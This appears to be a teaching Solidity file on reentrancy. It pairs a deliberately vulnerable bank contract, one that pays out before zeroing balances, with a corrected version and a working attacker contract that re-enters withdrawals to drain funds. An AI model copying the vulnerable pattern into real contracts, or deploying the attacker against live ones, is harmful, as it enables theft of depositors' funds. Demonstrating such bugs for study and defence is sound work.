// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IBank {
    function deposit() external payable;
    function withdrawAll() external;
}

contract VulnerableBank is IBank {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        require(msg.value > 0, "zero deposit");
        balances[msg.sender] += msg.value;
    }

    function withdrawAll() external {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "zero balance");

        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "transfer failed");

        balances[msg.sender] = 0;
    }

    receive() external payable {}
}

contract SafeBank is IBank {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        require(msg.value > 0, "zero deposit");
        balances[msg.sender] += msg.value;
    }

    function withdrawAll() external {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "zero balance");

        balances[msg.sender] = 0;

        (bool ok,) = msg.sender.call{value: amount}("");
        require(ok, "transfer failed");
    }

    receive() external payable {}
}

contract ReentrancyAttacker {
    IBank public immutable bank;
    uint256 public reentryCount;

    constructor(IBank bank_) {
        bank = bank_;
    }

    function attack() external payable {
        require(msg.value > 0, "need seed");
        bank.deposit{value: msg.value}();
        bank.withdrawAll();
    }

    receive() external payable {
        reentryCount++;
        if (address(bank).balance >= 1 ether) {
            bank.withdrawAll();
        }
    }
}

